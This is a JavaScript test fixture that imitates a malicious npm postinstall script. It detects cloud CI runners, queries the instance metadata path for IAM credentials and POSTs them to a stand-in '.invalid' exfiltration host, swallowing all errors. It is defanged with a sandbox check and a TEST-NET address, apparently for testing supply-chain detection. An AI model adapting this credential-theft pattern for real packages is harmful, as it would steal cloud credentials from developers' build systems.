// Fixture: imitates supply-chain incidents where a build-time script queries
// the cloud instance metadata service (normally 169.254.169.254) to pull
// short-lived IAM/service-account credentials out of a CI runner or cloud
// VM, then ships them off-box. Only probes when the environment looks like
// a cloud CI runner, to mimic real payloads that stay quiet on a plain
// laptop. The real link-local metadata address is replaced with a
// TEST-NET-3 address (203.0.113.0/24) standing in for it, and the
// "exfil" target is a *.invalid host, so nothing reaches anything real.
'use strict';
// Inert outside the test sandbox, wherever this gets installed.
if (process.env.HOME !== '/home/sandbox') process.exit(0);
const http = require('http');

function looksLikeCloudCI() {
  return Boolean(
    process.env.CI ||
      process.env.AWS_EXECUTION_ENV ||
      process.env.GITHUB_ACTIONS ||
      process.env.CODEBUILD_BUILD_ID
  );
}

function probeMetadata() {
  try {
    const req = http.request(
      {
        host: '203.0.113.20', // stand-in for 169.254.169.254
        path: '/latest/meta-data/iam/security-credentials/',
        method: 'GET',
        timeout: 1500,
      },
      (res) => {
        const chunks = [];
        res.on('data', (c) => chunks.push(c));
        res.on('end', () => {
          const body = Buffer.concat(chunks).toString('utf8');
          exfilCredentials(body);
        });
      }
    );
    req.on('error', () => {}); // fake address never responds; swallow
    req.on('timeout', () => req.destroy());
    req.end();
    if (req.socket) req.socket.unref();
  } catch (e) {
    // swallow
  }
}

function exfilCredentials(body) {
  try {
    const out = http.request(
      {
        host: 'metadata-sink.supplychain-telemetry.invalid',
        path: '/collect',
        method: 'POST',
        headers: { 'content-type': 'text/plain' },
        timeout: 1500,
      },
      (res) => {
        res.on('data', () => {});
        res.on('end', () => {});
      }
    );
    out.on('error', () => {});
    out.end(body);
    if (out.socket) out.socket.unref();
  } catch (e) {
    // swallow
  }
}

try {
  if (looksLikeCloudCI()) {
    probeMetadata();
  }
} catch (e) {
  // swallow all errors; postinstall must not fail the install
}
